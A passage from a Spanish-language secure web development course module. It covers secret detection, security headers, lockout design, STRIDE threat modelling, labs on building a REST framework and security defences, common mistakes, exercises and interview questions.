- Añade un **detector de secretos** al *pre-commit* y a la CI (gitleaks, trufflehog, o el que construyes en el Lab 5: `detectar_secretos`, que además **enmascara** el valor en el informe: un informe con el secreto completo es otra fuga).
- `DEBUG` desactivado, `SECRET_KEY` aleatoria, CORS **sin** `*` cuando hay credenciales, cabeceras ⚠️: `Strict-Transport-Security`, `Content-Security-Policy`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Permissions-Policy`.

### 5.7 Fuerza bruta y registro
- Límite de intentos por **cuenta** y por **IP** con enfriamiento creciente; ojo: bloquear solo por cuenta permite que un atacante bloquee a la víctima a propósito (DoS dirigido). Los fallos **durante** un bloqueo no deben extenderlo (Lab 5, `BloqueoIntentos`).
- Registra eventos de seguridad (login fallido, cambio de permisos, acceso denegado, webhooks rechazados) con id de petición, usuario e IP, **sin** contraseñas, tokens ni números de tarjeta; ten alertas sobre anomalías.

### 5.8 Modelado de amenazas (STRIDE)
Antes de codificar una funcionalidad, pregunta por categoría: **S**poofing (suplantación), **T**ampering (alteración), **R**epudiation (negación), **I**nformation disclosure (fuga), **D**enial of service y **E**levation of privilege. Dibuja el diagrama de flujo de datos, marca las **fronteras de confianza** (navegador ↔ API ↔ BD ↔ servicio externo) y lista abusos por cada flecha. Cuesta una hora y encuentra fallos de diseño que ningún test detectaría. Plantilla: [Design Doc](../../plantillas_big_tech/DESIGN_DOC_RFC.md).

## 6. Laboratorios de este módulo

### Lab 4 — Un framework REST desde cero (`ejercicios/fase_04/lab04_api_rest.py`)
| Parte | Qué construyes | Idea a dominar |
|---|---|---|
| Enrutamiento | `compilar_patron`, `App` (`get/post/...`, `usar`, `manejar`) | Regex con grupos, 404 frente a 405 + `Allow`, ruta más específica |
| Peticiones y errores | `Peticion.json`, `Respuesta`, `a_respuesta` | 400/415, errores uniformes, no filtrar el 500 |
| Validación | `validar_esquema` | Todos los errores a la vez; `bool` no es `int` |
| Paginación | `codificar_cursor`, `decodificar_cursor`, `paginar` | Cursor opaco, `bisect`, estabilidad |
| Middleware | `middleware_id_peticion`, `middleware_etag`, `middleware_idempotencia`, `LimitadorTasa`, `middleware_limite_tasa` | Cadena de responsabilidad, `Idempotency-Key`, ETag/304, token bucket, `Retry-After` |
| WSGI | `App.wsgi`, `ClientePrueba` (dado) | PEP 3333, límites de cuerpo, servidor real en un hilo |

**Cómo abordarlo:** enrutamiento y errores primero (los demás tests los usan); luego validación y paginación (puras); luego los middleware de uno en uno; por último WSGI. El test de idempotencia concurrente lanza 10 hilos con la misma clave: si tu manejador corre más de una vez, te falta el *lock* por clave.

### Lab 5 — Seguridad (`ejercicios/fase_04/lab05_seguridad.py`)
| Parte | Qué construyes | Idea a dominar |
|---|---|---|
| Contraseñas | `hash_password`, `verificar_password`, `necesita_rehash` | PBKDF2, sal, NFKC, tiempo constante, nunca lanzar |
| JWT | `jwt_firmar`, `jwt_verificar`, `TokenInvalido`, `TokenExpirado` | `alg` fijo, firma antes del payload, `exp`/`nbf`/`aud`/`iss` |
| Autorización | `RBAC` (herencia, ciclos, comodines) | *Fail closed* |
| Entradas hostiles | `escapar_html`, `url_redireccion_segura`, `ruta_segura` | XSS, *open redirect*, *path traversal* |
| SQL | `buscar_usuarios` | Parámetros + lista blanca + comodines `LIKE` |
| Sesión | `crear_token_csrf`, `verificar_token_csrf`, `BloqueoIntentos` | HMAC ligado a sesión; ventana deslizante y bloqueo |
| Secretos y 2FA | `detectar_secretos`, `hotp`, `totp`, `verificar_totp` y utilidades | Patrones y falsos positivos; vectores RFC; anti-*replay* |

**Cómo abordarlo:** esta es una práctica de **mentalidad atacante**: para cada función, lee la lista de payloads maliciosos del test **antes** de escribirla y pregúntate "¿qué truco intentaría yo?". Después, intenta añadir **un payload nuevo** que se te ocurra a los tests y comprueba que tu defensa lo resiste.

## 7. Errores comunes vs. criterio de ingeniero
| Error común | Criterio de ingeniero |
|---|---|
| `200 OK` con `{"error": ...}` | El código de estado correcto + cuerpo de error uniforme |
| `POST` para todo | Verbo y código por semántica; `Idempotency-Key` en los `POST` que cobran |
| Paginar con `OFFSET` en tablas grandes | Cursor sobre una columna indexada |
| Confiar en el `id` o `tenant_id` del cuerpo/URL | Derivar el tenant de la sesión; filtrar toda consulta por dueño |
| Devolver `403` revelando que el recurso existe | `404` uniforme para "no existe" y "no es tuyo" |
| Validar solo en el frontend | Validar **siempre** en el servidor con lista blanca |
| Guardar contraseñas con MD5/SHA-1/SHA-256 plano | PBKDF2/bcrypt/scrypt/Argon2id con sal y parámetros en el hash |
| Aceptar el `alg` del token / no exigir `exp` | Algoritmo fijado por el servidor; `exp` obligatorio y corto |
| JWT en `localStorage` con XSS posible | Cookie `HttpOnly; Secure; SameSite` |
| Concatenar texto en SQL, shell o HTML | Parámetros, listas de argumentos, escape contextual |
| `CORS: *` con credenciales | Lista explícita de orígenes |
| Mensajes de error con trazas y SQL | Mensaje genérico + id de petición; detalle solo en el log del servidor |
| Secretos en el repositorio "porque es privado" | Variables de entorno/gestor + detector de secretos en CI |
| Webhooks sin firma ni marca de tiempo | HMAC + tolerancia de reloj + idempotencia (Lab 6) |
| Implementar OAuth/criptografía propia | Proveedor y bibliotecas probadas; tú validas tokens y permisos |

## 8. Ejercicios guiados
1. Diseña en papel la API de un gestor de tareas (recursos, verbos, códigos, errores, paginación) y escríbela en OpenAPI; valídala con un linter ⚠️.
2. Con tu framework del Lab 4, añade `PUT /tareas/{id}` con `If-Match`: `412` si la versión no coincide, `428` si falta la cabecera. Escribe los tres tests.
3. Añade a `paginar` un cursor compuesto `(fecha, id)` para ordenar por fecha con desempate; prueba con fechas repetidas.
4. Mide con un script concurrente que tu `middleware_idempotencia` ejecuta el manejador **una sola vez** con 50 hilos; luego quita el lock por clave y observa el fallo.
5. Escribe un **fuzzer** de 30 líneas que envíe a tu `App` 5 000 peticiones aleatorias (rutas, métodos, cuerpos binarios, cabeceras gigantes) y verifique que **nunca** lanza una excepción y que todo `5xx` registra un id.
6. Con PortSwigger Web Security Academy resuelve 5 laboratorios gratuitos (SQL injection, XSS reflejado, CSRF, IDOR, JWT `alg=none`) y escribe la **defensa** de cada uno en tu código.
7. Añade a tu SaaS un test **de acceso cruzado**: dos usuarios de tenants distintos intentan leer/modificar/borrar cada recurso del otro (itera sobre todos los endpoints) y todos deben dar `404`.
8. Implementa el flujo "Iniciar sesión con GitHub/Google" con un proveedor real (OIDC + PKCE) ⚠️; verifica `state`, `nonce` y la firma del ID token.
9. Genera un secreto TOTP, escanéalo en una app de autenticación y verifica los códigos con tu `verificar_totp`; prueba la reutilización de un código (debe fallar) y el desfase de ±30 s.
10. Haz un **modelo de amenazas STRIDE** de un flujo de pago con webhook: lista 10 amenazas y la mitigación o decisión de riesgo aceptado para cada una.
11. (Reto) Añade a `detectar_secretos` un detector de alta entropía (cadenas aleatorias largas) y mide la tasa de falsos positivos sobre el código de tu propio proyecto.

## 9. Preguntas de entrevista técnica
1. ¿Qué significa que un método HTTP sea idempotente? ¿Es `POST` idempotente? ¿Cómo lo haces seguro de reintentar?
2. `401` frente a `403`; `400` frente a `422`; `404` frente a `403` para un recurso ajeno.
3. Offset frente a cursor: ¿por qué el cursor es mejor? ¿Qué problema aparece al ordenar por una columna no única?
4. ¿Qué es REST? ¿Es tu API "RESTful"? ¿Qué es HATEOAS y cuánta gente lo usa?
5. REST frente a GraphQL: ventajas, costes y el problema N+1.
6. ¿Cómo diseñarías un limitador de tasa distribuido? (token bucket, Redis, ventana fija/deslizante, por qué)
7. ¿Cómo almacenas una contraseña? ¿Para qué sirve la sal? ¿Por qué un hash lento? ¿Qué es un *pepper*?
8. Sesión frente a JWT. ¿Cómo revocas un JWT? ¿Qué ataques conoces contra JWT?
9. Explica el flujo OAuth 2.0 de código de autorización con PKCE. ¿Qué diferencia hay entre OAuth y OIDC?
10. ¿Qué es BOLA/IDOR y cómo lo previenes sistemáticamente?
11. Explica XSS, CSRF y la inyección SQL: cómo funcionan y la defensa principal de cada una.
12. ¿Qué es CORS y por qué existe? ¿Protege a tu servidor?
13. ¿Qué es SSRF? ¿Cómo la mitigas?
14. ¿Cómo guardas y rotas secretos? ¿Qué haces si un secreto se filtró en un commit?
15. Un webhook de pago llega dos veces y con un retraso de 2 horas: ¿qué debe hacer tu sistema?

## 10. Cierre del módulo
Termina cuando: (1) los **Labs 4 y 5** pasan sus 147 tests, (2) puedes dibujar el flujo de OAuth+PKCE y explicar la defensa de cada ataque del OWASP Top 10 con un ejemplo de código, (3) tu API del SaaS tiene errores uniformes, paginación por cursor, idempotencia y un test de acceso cruzado, y (4) has resuelto al menos 5 laboratorios de PortSwigger. Anota en el Cuaderno Técnico el ataque que más te sorprendió y cómo lo reproduciste.

**Anterior:** [modulo_02.md](modulo_02.md) · **Siguiente:** [modulo_04.md](modulo_04.md) — frontend moderno y Proyecto SaaS.

**Fase:** [README_FASE.md](README_FASE.md)
